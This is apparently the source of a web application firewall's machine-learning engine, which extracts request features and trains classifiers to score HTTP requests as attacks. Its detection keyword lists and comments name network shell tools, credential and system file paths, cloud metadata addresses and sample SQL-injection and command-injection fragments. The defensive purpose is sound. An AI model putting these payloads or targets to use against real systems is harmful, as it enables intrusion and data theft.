"""
BeeWAF Advanced ML Engine
=========================
Inspired by Cloudflare's WAF ML system with multiple models:

1. IsolationForest - Unsupervised anomaly detection
2. RandomForestClassifier - Supervised attack classification (WAF Attack Score)
3. GradientBoostingClassifier - Attack probability scoring (similar to Bot Score)

The ensemble uses weighted voting for final decision.
"""

import os
import csv
import json
import pickle
import re
import math
import time
import logging
import random
import threading
from typing import List, Dict, Any, Tuple, Optional
from urllib.parse import unquote, unquote_plus, urlparse, parse_qs
import urllib.parse as _urlparse
from collections import Counter

import numpy as np

try:
    from sklearn.ensemble import (
        IsolationForest,
        RandomForestClassifier,
        GradientBoostingClassifier,
        VotingClassifier
    )
    from sklearn.preprocessing import StandardScaler
    from sklearn.model_selection import train_test_split, StratifiedKFold, cross_validate
    from sklearn.metrics import (
        classification_report,
        confusion_matrix,
        accuracy_score,
        precision_score,
        recall_score,
        f1_score,
        roc_auc_score
    )
    from sklearn.pipeline import Pipeline
    SKLEARN_AVAILABLE = True
except ImportError:
    SKLEARN_AVAILABLE = False

try:
    import joblib
except ImportError:
    joblib = None

log = logging.getLogger("beewaf.ml_engine")

# ==================== FEATURE EXTRACTION ====================

# Attack pattern keywords for feature extraction
# IMPORTANT: Only keep keywords that are technically specific to attacks.
# Common English words (or, and, null, cat, id, echo) generate huge FP noise
# and have near-zero feature importance — removed in v8.3 cleanup.
SQL_KEYWORDS = [
    # SQL-specific constructs — not common English words
    'select', 'union', 'insert', 'update', 'delete', 'drop',
    'exec', 'execute', 'xp_', 'sp_', 'waitfor', 'delay',
    'benchmark', 'sleep', 'group by', 'order by',
    'information_schema', 'sysobjects', 'pg_catalog',
    'load_file', 'into outfile', 'into dumpfile',
]

XSS_KEYWORDS = [
    # XSS-specific — removed generic words: document, window, location, cookie
    'onerror', 'onload', 'onclick', 'onmouseover', 'onfocus',
    'javascript:', 'vbscript:', 'data:text/html',
    'innerhtml', 'outerhtml', 'fromcharcode', 'string.fromcharcode',
    '<script', '</script', 'alert(', 'confirm(', 'prompt(',
]

CMD_KEYWORDS = [
    # Commands that require shell context — removed common words: cat, ls, id, echo, cp, mv, dir
    'whoami', 'wget', 'curl', 'nc ', 'ncat',
    '/bin/bash', '/bin/sh', '/bin/dash',
    'powershell', 'cmd.exe', 'certutil',
    'chmod', 'chown', 'rm -', 'system(', 'exec(',
]

# Shell injection pattern regex — pipe/semicolon/backtick/subshell + common cmd verbs
import re as _re
_SHELL_CMD_VERBS = (
    r'cat|ls|id|whoami|echo|rm|wget|curl|nc|bash|sh|python|perl|ruby|php'
    r'|uname|passwd|shadow|ifconfig|netstat|ps|kill|chmod|chown|nmap|ping'
    r'|touch|mkdir|cp|mv|dd|tar|gzip|base64|xxd|awk|sed|grep|find|xargs'
)
_SHELL_PIPE_RE = _re.compile(
    r'[|;`&]\s*(' + _SHELL_CMD_VERBS + r')\b'            # |cat, ;ls, `id`, &wget
    r'|\$\([^)]{1,100}\)'                                  # $(cmd)
    r'|`[^`]{1,100}`',                                     # `cmd`
    _re.IGNORECASE
)

PATH_KEYWORDS = [
    # Path traversal — specific file paths, not generic words
    '../', '..\\',
    'etc/passwd', 'etc/shadow', 'etc/hosts',
    'windows/system32', 'boot.ini', 'win.ini',
    'proc/self', 'proc/version', 'dev/null',
]

SSRF_KEYWORDS = [
    # SSRF-specific targets
    '169.254.169.254',  # AWS metadata
    'metadata.google.internal',  # GCP metadata
    'file://', 'gopher://', 'dict://',
    '127.0.0.1', '0.0.0.0',
    'localhost',
]

# Special characters weights
DANGEROUS_CHARS = {
    # High signal — almost exclusively attack payloads
    "'": 3,     # SQLi: OR '1'='1
    '<': 3,     # XSS: <script>, <img onerror=
    '>': 3,     # XSS closing tags
    ';': 3,     # CMDI/SQLi: cmd; rm -rf, DROP TABLE;
    '`': 3,     # CMDI: `id`, `cat /etc/passwd`
    '\x00': 5,  # Null byte injection
    # Medium signal — present in attacks, rare in well-formed normal requests
    '|': 2,     # CMDI pipe: cmd|cat
    '$': 2,     # CMDI/SSTI: $(cmd), ${7*7} — shell_pipe_score also catches $(cmd)
    '\n': 2,    # CRLF injection
    '\r': 2,
    '\\': 2,    # Path traversal: ..\..\ (Windows)
    # REMOVED — too common in normal content causing massive FPs:
    # '(' ')' — math: f(x)=(a+b), code: alert(1) — XSS_KEYWORDS catch 'alert(' directly
    # '{' '}' — JSON bodies always have these; SSTI caught by nested_bracket_depth+entropy
    # '"' — ubiquitous in JSON bodies
    # '&' — query param separator: key=v1&key2=v2
    # '/' — URL path separator: /api/v1/resource
    # '=' — query param assignment: key=value
    # '%' — URL encoding: %20, %2F (tracked by url_encoding_count)
    # '[', ']' — array query params: brand[]=apple (tracked by nested_bracket_depth)
    # '!' — passwords: P@ss!
    # '#' — URL anchors, C# language name (tracked by comment_patterns --//**/)
    # '\t' — rarely attack-specific
}


class FeatureExtractor:
    """
    Advanced feature extraction for HTTP requests.
    Extracts 35+ features for ML models.
    """
    
    def __init__(self):
        self.feature_names = [
            # Length features (6)
            'url_length', 'path_length', 'query_length', 'body_length',
            'header_count', 'cookie_length',
            # Character distribution features (8)
            'special_char_count', 'special_char_ratio', 'dangerous_char_score',
            'uppercase_ratio', 'digit_ratio', 'non_ascii_count',
            'max_char_repeat', 'entropy',
            # Keyword features (5)
            'sql_keyword_count', 'xss_keyword_count', 'cmd_keyword_count',
            'path_traversal_count', 'ssrf_keyword_count',
            # Encoding features (4)
            'url_encoding_count', 'double_encoding_count',
            'hex_encoding_count', 'unicode_encoding_count',
            # Structural features (7)
            'param_count', 'nested_bracket_depth', 'comment_patterns',
            'null_byte_count', 'whitespace_anomaly', 'method_encoded',
            'suspicious_extension',
            # Context features (7)
            'unique_char_ratio', 'path_depth', 'query_key_anomaly',
            'body_is_json', 'mixed_case_keywords',
            # Behavioral features (2)
            'method_body_mismatch', 'content_type_mismatch',
            # Shell injection feature (1)
            'shell_pipe_score',
        ]
    
    # Headers that are real attack surfaces (Log4Shell, injection, SSRF via header).
    # Excludes standard informational headers (Accept*, Content-Type, Cookie, Authorization)
    # which produce massive FP from normal values like "fr-FR,fr;q=0.9" or Bearer tokens.
    _ATTACK_SURFACE_HEADERS = frozenset({
        # DO NOT include user-agent or referer — browser UAs contain "(;)/." chars that
        # cause massive FP, and Chrome versions like "120.0.0.0" match the 0.0.0.0 SSRF
        # keyword. The regex layer (9824 rules) catches Log4Shell/scanner UAs.
        'x-forwarded-for', 'x-forwarded-host',
        'x-real-ip', 'x-api-version', 'x-original-url', 'x-rewrite-url',
        'x-remote-ip', 'x-originating-ip', 'x-client-ip', 'host',
        'x-custom-ip-authorization', 'x-cluster-client-ip',
    })

    def extract_features(self, url: str, body: str, headers: Dict[str, str],
                        method: str = 'GET') -> np.ndarray:
        """Extract all features from a request."""
        # Only include header values for known attack surfaces (User-Agent, X-Forwarded-For,
        # etc.). Standard headers like Accept-Language, Cookie, Authorization, Content-Type
        # carry no attack payloads in practice but their normal values (semicolons, base64,
        # URLs) cause massive false positives if included verbatim.
        h = headers or {}
        attack_header_text = ' '.join(
            str(v) for k, v in h.items()
            if k.lower() in self._ATTACK_SURFACE_HEADERS
            or (k.lower().startswith('x-') and k.lower() not in (
                'x-request-id', 'x-correlation-id', 'x-trace-id',
                'x-b3-traceid', 'x-b3-spanid', 'x-amz-date',
            ))
        )
        full_text = f"{url} {body} {attack_header_text}".strip()
        decoded_text = self._safe_decode(full_text)
        
        features = []
        
        # === Length features ===
        parsed_url = urlparse(url) if url else urlparse('')
        features.append(len(url) if url else 0)  # url_length
        features.append(len(parsed_url.path))  # path_length
        features.append(len(parsed_url.query))  # query_length
        features.append(len(body) if body else 0)  # body_length
        features.append(len(headers) if headers else 0)  # header_count
        features.append(len(headers.get('cookie', '') if headers else ''))  # cookie_length
        
        # === Character distribution features ===
        features.append(self._count_special_chars(decoded_text))  # special_char_count
        features.append(self._special_char_ratio(decoded_text))  # special_char_ratio
        features.append(self._dangerous_char_score(decoded_text))  # dangerous_char_score
        features.append(self._uppercase_ratio(decoded_text))  # uppercase_ratio
        features.append(self._digit_ratio(decoded_text))  # digit_ratio
        features.append(self._count_non_ascii(decoded_text))  # non_ascii_count
        features.append(self._max_char_repeat(decoded_text))  # max_char_repeat
        features.append(self._calculate_entropy(decoded_text))  # entropy
        
        # === Keyword features ===
        lower_text = decoded_text.lower()
        features.append(self._count_keywords(lower_text, SQL_KEYWORDS))  # sql_keyword_count
        features.append(self._count_keywords(lower_text, XSS_KEYWORDS))  # xss_keyword_count
        features.append(self._count_keywords(lower_text, CMD_KEYWORDS))  # cmd_keyword_count
        features.append(self._count_keywords(lower_text, PATH_KEYWORDS))  # path_traversal_count
        features.append(self._count_keywords(lower_text, SSRF_KEYWORDS))  # ssrf_keyword_count
        
        # === Encoding features ===
        features.append(self._count_url_encoding(full_text))  # url_encoding_count
        features.append(self._count_double_encoding(full_text))  # double_encoding_count
        features.append(self._count_hex_encoding(full_text))  # hex_encoding_count
        features.append(self._count_unicode_encoding(full_text))  # unicode_encoding_count
        
        # === Structural features ===
        features.append(self._count_params(url, body))  # param_count
        features.append(self._nested_bracket_depth(decoded_text))  # nested_bracket_depth
        features.append(self._count_comment_patterns(decoded_text))  # comment_patterns
        features.append(decoded_text.count('\x00'))  # null_byte_count
        features.append(self._whitespace_anomaly(decoded_text))  # whitespace_anomaly
        features.append(1 if '%' in method else 0)  # method_encoded
        features.append(self._suspicious_extension(url))  # suspicious_extension
        
        # === Context features ===
        features.append(self._unique_char_ratio(decoded_text))    # unique_char_ratio
        features.append(self._path_depth(url))                    # path_depth
        features.append(self._query_key_anomaly(url))             # query_key_anomaly
        features.append(self._body_is_json(body))                 # body_is_json
        features.append(self._mixed_case_keywords(decoded_text))  # mixed_case_keywords

        # === Behavioral features ===
        features.append(self._method_body_mismatch(method, body))           # method_body_mismatch
        features.append(self._content_type_mismatch(headers, body, method)) # content_type_mismatch

        # === Shell injection feature ===
        features.append(len(_SHELL_PIPE_RE.findall(decoded_text)))  # shell_pipe_score

        return np.array(features, dtype=np.float32)
    
    def _safe_decode(self, text: str) -> str:
        """Safely decode URL-encoded text."""
        if not text:
            return ''
        try:
            # Try double decoding to catch double-encoded attacks
            decoded = unquote(unquote(text))
            return decoded
        except Exception:
            return text
    
    # Standard URL / form / JSON chars that are NOT attack-specific.
    # These appear heavily in normal modern API traffic (query params, path separators,
    # URL encoding, array notation, timestamps, etc.) and must not inflate the count.
    # Standard URL / form / JSON / math chars that are NOT attack-specific.
    # Added ( ) { } ^ $ — these appear in math formulas, JSON, regex patterns.
    # Attack functions like alert(, system(, SLEEP( are caught by keyword lists.
    # SSTI {{ }} is caught by nested_bracket_depth. Shell $() by shell_pipe_score.
    _URL_SAFE_SPECIAL = frozenset('=&/?%.-+_@[],:#~*!" (){}^$')

    def _count_special_chars(self, text: str) -> int:
        """Count attack-relevant special chars only — exclude standard URL/form/JSON syntax."""
        return sum(1 for c in text
                   if not c.isalnum() and c not in self._URL_SAFE_SPECIAL)

    def _special_char_ratio(self, text: str) -> float:
        """Ratio of attack-specific special chars to total text length."""
        if not text:
            return 0.0
        special = sum(1 for c in text
                      if not c.isalnum() and c not in self._URL_SAFE_SPECIAL)
        return special / len(text)
    
    def _dangerous_char_score(self, text: str) -> float:
        """Calculate weighted score for dangerous characters."""
        return sum(DANGEROUS_CHARS.get(c, 0) for c in text)
    
    def _uppercase_ratio(self, text: str) -> float:
        """Calculate ratio of uppercase characters."""
        if not text:
            return 0.0
        alpha = sum(1 for c in text if c.isalpha())
        if alpha == 0:
            return 0.0
        upper = sum(1 for c in text if c.isupper())
        return upper / alpha
    
    def _digit_ratio(self, text: str) -> float:
        """Calculate ratio of digits."""
        if not text:
            return 0.0
        return sum(1 for c in text if c.isdigit()) / len(text)
    
    def _count_non_ascii(self, text: str) -> int:
        """Count non-ASCII characters."""
        return sum(1 for c in text if ord(c) > 127)
    
    def _max_char_repeat(self, text: str) -> int:
        """Find maximum consecutive character repetition."""
        if not text:
            return 0
        max_repeat = 1
        current = 1
        for i in range(1, len(text)):
            if text[i] == text[i-1]:
                current += 1
                max_repeat = max(max_repeat, current)
            else:
                current = 1
        return max_repeat
    
    def _calculate_entropy(self, text: str) -> float:
        """Calculate Shannon entropy of the text."""
        if not text:
            return 0.0
        counter = Counter(text)
        length = len(text)
        entropy = 0.0
        for count in counter.values():
            if count > 0:
                p = count / length
                entropy -= p * math.log2(p)
        return entropy
    
    def _count_keywords(self, text: str, keywords: List[str]) -> int:
        """Count keyword occurrences."""
        return sum(text.count(kw) for kw in keywords)
    
    # Only count encoding of chars that are attack-relevant when URL-encoded.
    # Innocuous encodings like %40 (@), %20 (space), %2B (+), %21 (!), %2F (/)
    # are normal URL/form hygiene and must NOT inflate this feature.
    # Only count encoding of chars that remain dangerous after DANGEROUS_CHARS revision.
    # Removed: %24 ($) — regex end-anchor; %28/%29 (() )) — math/code; %7b/%7d ({}) — JSON.
    # These are now in _URL_SAFE_SPECIAL and their decoded forms have no weight in DANGEROUS_CHARS.
    _DANGEROUS_ENCODED = frozenset({
        '%27',              # ' — SQLi
        '%22',              # " — quote injection
        '%3c', '%3C',       # < — XSS
        '%3e', '%3E',       # > — XSS
        '%7c', '%7C',       # | — pipe CMDI
        '%3b', '%3B',       # ; — CMDI/SQLi terminator
        '%60',              # ` — backtick CMDI
        '%00',              # NUL byte
        '%0a', '%0A',       # \n — CRLF injection
        '%0d', '%0D',       # \r — CRLF injection
    })

    def _count_url_encoding(self, text: str) -> int:
        """Count URL-encoded attack chars only (ignores %40=@, %2B=+, %20=space, etc.)."""
        lower = text.lower()
        return sum(lower.count(enc) for enc in self._DANGEROUS_ENCODED)
    
    def _count_double_encoding(self, text: str) -> int:
        """Count double-encoded sequences."""
        return len(re.findall(r'%25[0-9a-fA-F]{2}', text))
    
    def _count_hex_encoding(self, text: str) -> int:
        """Count hex-encoded sequences (0x...)."""
        return len(re.findall(r'0x[0-9a-fA-F]+', text))
    
    def _count_unicode_encoding(self, text: str) -> int:
        """Count unicode escape sequences."""
        return len(re.findall(r'\\u[0-9a-fA-F]{4}|&#x?[0-9a-fA-F]+;?', text))
    
    def _count_params(self, url: str, body: str) -> int:
        """Count total parameters."""
        count = 0
        if url:
            parsed = urlparse(url)
            count += len(parse_qs(parsed.query))
        if body:
            # Count & separated params
            count += body.count('&') + 1 if '=' in body else 0
        return count
    
    def _nested_bracket_depth(self, text: str) -> int:
        """Calculate maximum nested bracket depth."""
        max_depth = 0
        depth = 0
        for c in text:
            if c in '([{<':
                depth += 1
                max_depth = max(max_depth, depth)
            elif c in ')]}>':
                depth = max(0, depth - 1)
        return max_depth
    
    def _count_comment_patterns(self, text: str) -> int:
        """Count SQL/code comment patterns — excluding :// (protocol separator)."""
        # Catch SQL/HTML block comments. '//' excluded (every http:// triggers it).
        # '#' excluded: C# language name URL-encoded (%23) causes FP; SQL/shell
        # '#' comments are caught by sql_keyword_count + cmd_keyword_count.
        patterns = ['--', '/*', '*/', '<!--', '-->']
        return sum(text.count(p) for p in patterns)
    
    def _whitespace_anomaly(self, text: str) -> int:
        """Detect unusual whitespace patterns."""
        anomalies = 0
        # Multiple consecutive spaces
        anomalies += len(re.findall(r' {3,}', text))
        # Tab characters in URL/params
        anomalies += text.count('\t')
        # Newlines in unexpected places
        anomalies += text.count('\n') + text.count('\r')
        return anomalies
    
    def _suspicious_extension(self, url: str) -> int:
        """Check for suspicious file extensions."""
        if not url:
            return 0
        suspicious = ['.php', '.asp', '.aspx', '.jsp', '.cgi', '.pl', '.py',
                     '.sh', '.bash', '.exe', '.dll', '.bat', '.cmd', '.ps1',
                     '.bak', '.old', '.tmp', '.swp', '.config', '.env']
        url_lower = url.lower()
        return sum(1 for ext in suspicious if ext in url_lower)
    
    def _unique_char_ratio(self, text: str) -> float:
        """Ratio of unique characters to total length.
        Low ratio (e.g. 'aaaaaaa') signals obfuscation padding; high ratio signals entropy.
        Complements _calculate_entropy for detecting repetition-based evasion."""
        if not text:
            return 0.0
        return len(set(text)) / len(text)
    
    def _path_depth(self, url: str) -> int:
        """Count path depth (number of / in path)."""
        if not url:
            return 0
        parsed = urlparse(url)
        return parsed.path.count('/')
    
    def _query_key_anomaly(self, url: str) -> int:
        """Detect injection characters inside query parameter *names* (not values).
        Common params like id, q, p, page, sort are never suspicious by length alone."""
        if not url:
            return 0
        parsed = urlparse(url)
        anomalies = 0
        for key in parse_qs(parsed.query):
            # Injection chars in a param *name* are always suspicious
            if any(c in key for c in "'\"><;{}$"):
                anomalies += 2
            # Prototype pollution via param name
            if key in ('__proto__', 'constructor', 'prototype'):
                anomalies += 3
        return anomalies
    
    def _body_is_json(self, body: str) -> int:
        """Check if body looks like valid JSON (indicates normal API request)."""
        if not body:
            return 0
        body = body.strip()
        if (body.startswith('{') and body.endswith('}')) or \
           (body.startswith('[') and body.endswith(']')):
            try:
                json.loads(body)
                return 1
            except Exception:
                return 0
        return 0
    
    def _mixed_case_keywords(self, text: str) -> int:
        """Count SQL/XSS keywords with mixed case (evasion attempt)."""
        if not text:
            return 0
        keywords = ['select', 'union', 'script', 'alert', 'onerror', 'onload']
        count = 0
        for kw in keywords:
            idx = text.lower().find(kw)
            if idx != -1:
                found = text[idx:idx+len(kw)]
                if found != kw and found != kw.upper():
                    count += 1
        return count

    def _method_body_mismatch(self, method: str, body: str) -> int:
        """Detect HTTP method / body anomalies that indicate attack or misconfiguration.
        GET/HEAD/DELETE with a non-trivial body is unusual and warrants extra scrutiny."""
        method = (method or '').upper()
        has_body = bool(body and body.strip())
        # GET or HEAD with a body > 50 chars is suspicious
        if method in ('GET', 'HEAD') and has_body and len(body) > 50:
            return 1
        # DELETE with a large body is atypical
        if method == 'DELETE' and has_body and len(body) > 200:
            return 1
        return 0

    def _content_type_mismatch(self, headers: Dict[str, str], body: str, method: str) -> int:
        """Detect Content-Type vs actual body format mismatches (smuggling, evasion)."""
        if not headers or not body:
            return 0
        ct = headers.get('content-type', headers.get('Content-Type', '')).lower()
        body_stripped = body.strip()
        if not ct:
            return 0
        # Declared JSON but body is not JSON
        if 'application/json' in ct:
            if not (body_stripped.startswith('{') or body_stripped.startswith('[')):
                return 1
        # Declared form-urlencoded but body looks like JSON
        if 'application/x-www-form-urlencoded' in ct:
            if body_stripped.startswith('{') and body_stripped.endswith('}'):
                return 1
        # Declared XML but body starts with neither < nor <?
        if ('application/xml' in ct or 'text/xml' in ct):
            if not body_stripped.startswith('<'):
                return 1
        return 0


# ==================== ML MODELS ====================

class BeeWAFMLEngine:
    """
    Advanced ML Engine with multiple models for attack detection.
    Similar to Cloudflare's approach with ensemble learning.
    """
    
    def __init__(self):
        self.feature_extractor = FeatureExtractor()
        self.scaler = StandardScaler() if SKLEARN_AVAILABLE else None
        
        # Model 1: Isolation Forest (Unsupervised Anomaly Detection)
        self.isolation_forest = None
        
        # Model 2: Random Forest (Supervised Classification - WAF Attack Score)
        self.random_forest = None
        
        # Model 3: Gradient Boosting (Probability Scoring - similar to Bot Score)
        self.gradient_boosting = None
        
        # Ensemble weights (tunable) - prioritize supervised models
        self.weights = {
            'isolation_forest': 0.0,   # v7.0: Disabled - only 77% accuracy, causes FPs
            'random_forest': 0.45,     # High weight - best for classification
            'gradient_boosting': 0.55  # v7.0: Increased - best accuracy (95.2%)
        }

        # 0.70: best trade-off after FP audit — all known attacks score ≥0.83,
        # while FP-prone borderline cases (GraphQL, 2FA JSON, contact forms) score 0.60-0.67.
        self.attack_threshold = 0.70

        # Training stats
        self.is_trained = False
        self.training_stats = {}
        self.last_trained_at: Optional[float] = None

        # ── ML Lifecycle ──────────────────────────────────────────────────────
        # "observation": ML runs but never blocks — collect traffic for training
        # "active":      ML blocks when attack_score >= threshold
        self.lifecycle_mode: str = "observation"

        # Labeled dataset buffer — collected from real traffic + user feedback
        self._dataset: List[Dict] = []
        self._dataset_lock = threading.Lock()
        self._dataset_max_size: int = 100_000
        # Auto-save: dataset path set by load_dataset(), saves every _AUTOSAVE_EVERY samples
        self._autosave_path: str = ""
        # FIX BLOCKER B2: separate model save path. Without this, _auto_retrain
        # passed the dataset JSONL path to engine.save() which writes a binary
        # pickle, then save_dataset() overwrote it back with JSONL — meaning the
        # newly trained model was never persisted.
        self._model_save_path: str = ""
        self._AUTOSAVE_EVERY: int = 500
        # Guard against concurrent auto-retrain runs (1 retrain takes 30-120s)
        self._retrain_in_progress: bool = False
        self._retrain_lock = threading.Lock()

        # Baseline training features saved after initial train() call.
        # Used by train_from_dataset() to anchor incremental retrains on real traffic
        # so that calling retrain with only 200 feedback samples doesn't erase
        # the knowledge from 45K CSIC/httpparams/yangyang samples.
        # Industry practice: Wallarm, F5 ASM, Imperva all keep a baseline snapshot.
        self._X_baseline: Optional[np.ndarray] = None
        self._y_baseline: Optional[np.ndarray] = None
        # How many baseline samples to mix in during incremental retrain.
        # Scales with feedback buffer size so real traffic gradually takes over.
        self._BASELINE_RATIO: float = 5.0   # use 5× as many baseline as feedback
    
    def train(self, X: np.ndarray, y: np.ndarray, 
              test_size: float = 0.2) -> Dict[str, Any]:
        """
        Train all models on labeled data.
        
        Args:
            X: Feature matrix
            y: Labels (0=normal, 1=attack)
            test_size: Fraction for test set
            
        Returns:
            Training statistics and metrics
        """
        if not SKLEARN_AVAILABLE:
            return {'ok': False, 'error': 'sklearn not available'}
        
        log.info(f"Training ML models on {len(X)} samples...")
        
        # Split data
        X_train, X_test, y_train, y_test = train_test_split(
            X, y, test_size=test_size, random_state=42, stratify=y
        )
        
        # Scale features
        X_train_scaled = self.scaler.fit_transform(X_train)
        X_test_scaled = self.scaler.transform(X_test)
        
        results = {}
        
        # Train Model 1: Isolation Forest (only if weight > 0 — currently disabled)
        if self.weights.get('isolation_forest', 0) > 0:
            log.info("Training Isolation Forest...")
            self.isolation_forest = IsolationForest(
                n_estimators=200,
                contamination=float(np.mean(y)),
                max_samples='auto',
                max_features=1.0,
                bootstrap=False,
                random_state=42,
                n_jobs=-1
            )
            self.isolation_forest.fit(X_train_scaled)
            if_pred = self.isolation_forest.predict(X_test_scaled)
            if_pred_binary = np.where(if_pred == -1, 1, 0)
            results['isolation_forest'] = {
                'accuracy': accuracy_score(y_test, if_pred_binary),
                'precision': precision_score(y_test, if_pred_binary, zero_division=0),
                'recall': recall_score(y_test, if_pred_binary, zero_division=0),
                'f1': f1_score(y_test, if_pred_binary, zero_division=0)
            }
        else:
            log.info("Isolation Forest skipped (weight=0 — disabled in ensemble)")
            results['isolation_forest'] = {'note': 'disabled', 'weight': 0}
        
        # Train Model 2: Random Forest
        log.info("Training Random Forest Classifier...")
        self.random_forest = RandomForestClassifier(
            n_estimators=200,
            max_depth=20,
            min_samples_split=5,
            min_samples_leaf=2,
            max_features='sqrt',
            class_weight='balanced',
            random_state=42,
            n_jobs=-1
        )
        self.random_forest.fit(X_train_scaled, y_train)
        
        # Evaluate RF
        rf_pred = self.random_forest.predict(X_test_scaled)
        rf_proba = self.random_forest.predict_proba(X_test_scaled)[:, 1]
        results['random_forest'] = {
            'accuracy': accuracy_score(y_test, rf_pred),
            'precision': precision_score(y_test, rf_pred, zero_division=0),
            'recall': recall_score(y_test, rf_pred, zero_division=0),
            'f1': f1_score(y_test, rf_pred, zero_division=0),
            'roc_auc': roc_auc_score(y_test, rf_proba)
        }
        
        # Train Model 3: Gradient Boosting
        # GradientBoosting has no class_weight param; compensate via sample_weight.
        log.info("Training Gradient Boosting Classifier...")
        n0 = np.sum(y_train == 0)
        n1 = np.sum(y_train == 1)
        w0 = len(y_train) / (2.0 * n0) if n0 else 1.0
        w1 = len(y_train) / (2.0 * n1) if n1 else 1.0
        gb_sample_weight = np.where(y_train == 1, w1, w0)

        self.gradient_boosting = GradientBoostingClassifier(
            n_estimators=200,
            max_depth=6,
            learning_rate=0.08,
            min_samples_split=5,
            min_samples_leaf=2,
            subsample=0.75,
            max_features='log2',
            random_state=42
        )
        self.gradient_boosting.fit(X_train_scaled, y_train, sample_weight=gb_sample_weight)
        
        # Evaluate GB
        gb_pred = self.gradient_boosting.predict(X_test_scaled)
        gb_proba = self.gradient_boosting.predict_proba(X_test_scaled)[:, 1]
        results['gradient_boosting'] = {
            'accuracy': accuracy_score(y_test, gb_pred),
            'precision': precision_score(y_test, gb_pred, zero_division=0),
            'recall': recall_score(y_test, gb_pred, zero_division=0),
            'f1': f1_score(y_test, gb_pred, zero_division=0),
            'roc_auc': roc_auc_score(y_test, gb_proba)
        }
        
        # Ensemble evaluation (hold-out)
        ensemble_proba = self._ensemble_predict_proba(X_test_scaled)
        ensemble_pred = (ensemble_proba >= self.attack_threshold).astype(int)
        results['ensemble'] = {
            'accuracy': accuracy_score(y_test, ensemble_pred),
            'precision': precision_score(y_test, ensemble_pred, zero_division=0),
            'recall': recall_score(y_test, ensemble_pred, zero_division=0),
            'f1': f1_score(y_test, ensemble_pred, zero_division=0),
            'roc_auc': roc_auc_score(y_test, ensemble_proba)
        }

        # 5-fold stratified cross-validation on the full dataset for reliable estimates
        log.info("Running 5-fold stratified cross-validation...")
        cv = StratifiedKFold(n_splits=5, shuffle=True, random_state=42)
        # Use Pipeline to avoid data leakage (scaler fit only on train fold)
        rf_pipe = Pipeline([('scaler', StandardScaler()), ('clf', RandomForestClassifier(
            n_estimators=200, max_depth=20, min_samples_split=5, min_samples_leaf=2,
            max_features='sqrt', class_weight='balanced', random_state=42, n_jobs=-1
        ))])
        gb_pipe = Pipeline([('scaler', StandardScaler()), ('clf', GradientBoostingClassifier(
            n_estimators=200, max_depth=6, learning_rate=0.08, min_samples_split=5,
            min_samples_leaf=2, subsample=0.75, max_features='log2', random_state=42
        ))])
        cv_scoring = ['accuracy', 'precision', 'recall', 'f1', 'roc_auc']
        rf_cv = cross_validate(rf_pipe, X, y, cv=cv, scoring=cv_scoring, n_jobs=-1)
        gb_cv = cross_validate(gb_pipe, X, y, cv=cv, scoring=cv_scoring, n_jobs=-1)
        results['cross_validation'] = {
            'random_forest': {
                metric: {
                    'mean': float(rf_cv[f'test_{metric}'].mean()),
                    'std': float(rf_cv[f'test_{metric}'].std())
                }
                for metric in cv_scoring
            },
            'gradient_boosting': {
                metric: {
                    'mean': float(gb_cv[f'test_{metric}'].mean()),
                    'std': float(gb_cv[f'test_{metric}'].std())
                }
                for metric in cv_scoring
            }
        }
        log.info(
            f"CV done — RF f1={rf_cv['test_f1'].mean():.4f}±{rf_cv['test_f1'].std():.4f}, "
            f"GB f1={gb_cv['test_f1'].mean():.4f}±{gb_cv['test_f1'].std():.4f}"
        )

        # Feature importance from Random Forest
        feature_importance = dict(zip(
            self.feature_extractor.feature_names,
            self.random_forest.feature_importances_
        ))
        top_features = sorted(
            feature_importance.items(), 
            key=lambda x: x[1], 
            reverse=True
        )[:10]
        
        self.is_trained = True
        self.last_trained_at = time.time()
        self.training_stats = {
            'ok': True,
            'samples_total': len(X),
            'samples_train': len(X_train),
            'samples_test': len(X_test),
            'attack_ratio': float(np.mean(y)),
            'models': results,
            'top_features': top_features,
            'confusion_matrix': confusion_matrix(y_test, ensemble_pred).tolist(),
            'threshold': self.attack_threshold,
            'weights': dict(self.weights),
        }
        
        log.info(f"Training complete. Ensemble F1: {results['ensemble']['f1']:.4f}")

        # Save a downsampled baseline snapshot for incremental retrains.
        # Industry practice (Wallarm / F5 ASM): keep foundation data so that
        # future retrain-from-feedback doesn't forget the initial broad coverage.
        # We keep at most 30K samples to limit PKL size (~2 MB compressed).
        _MAX_BASELINE = 30_000
        if len(X) > _MAX_BASELINE:
            rng = np.random.default_rng(42)
            # Stratified downsample — preserve class ratio
            idx0 = np.where(y == 0)[0]
            idx1 = np.where(y == 1)[0]
            n0 = int(_MAX_BASELINE * len(idx0) / len(y))
            n1 = _MAX_BASELINE - n0
            sel0 = rng.choice(idx0, min(n0, len(idx0)), replace=False)
            sel1 = rng.choice(idx1, min(n1, len(idx1)), replace=False)
            sel = np.concatenate([sel0, sel1])
            self._X_baseline = X[sel].astype(np.float32)
            self._y_baseline = y[sel].astype(np.int8)
        else:
            self._X_baseline = X.astype(np.float32)
            self._y_baseline = y.astype(np.int8)

        return self.training_stats
    
    def _ensemble_predict_proba(self, X_scaled: np.ndarray) -> np.ndarray:
        """Get weighted ensemble probability."""
        proba = np.zeros(len(X_scaled))
        
        # Isolation Forest contribution
        if self.isolation_forest is not None:
            if_scores = -self.isolation_forest.decision_function(X_scaled)
            if_proba = (if_scores - if_scores.min()) / (if_scores.max() - if_scores.min() + 1e-10)
            proba += self.weights['isolation_forest'] * if_proba
        
        # Random Forest contribution
        if self.random_forest is not None:
            rf_proba = self.random_forest.predict_proba(X_scaled)[:, 1]
            proba += self.weights['random_forest'] * rf_proba
        
        # Gradient Boosting contribution
        if self.gradient_boosting is not None:
            gb_proba = self.gradient_boosting.predict_proba(X_scaled)[:, 1]
            proba += self.weights['gradient_boosting'] * gb_proba
        
        return proba
    
    def predict(self, url: str, body: str, headers: Dict[str, str],
                method: str = 'GET') -> Dict[str, Any]:
        """
        Predict if a request is an attack.
        
        Returns:
            Dict with:
            - is_attack: bool
            - attack_score: float (0-1 probability)
            - model_scores: individual model scores
            - attack_type: predicted attack type (if available)
        """
        if not self.is_trained:
            return {
                'is_attack': False,
                'attack_score': 0.0,
                'model_scores': {},
                'reason': 'model_not_trained'
            }
        
        # Quick check for obviously safe requests (reduces false positives)
        if self._is_obviously_safe(url, body, method):
            return {
                'is_attack': False,
                'attack_score': 0.0,
                'model_scores': {'quick_check': 'safe'},
                'attack_type': None
            }
        
        # Extract features
        features = self.feature_extractor.extract_features(url, body, headers, method)
        features_scaled = self.scaler.transform([features])
        
        # Get individual model scores
        model_scores = {}

        # Isolation Forest (only if enabled in ensemble weights)
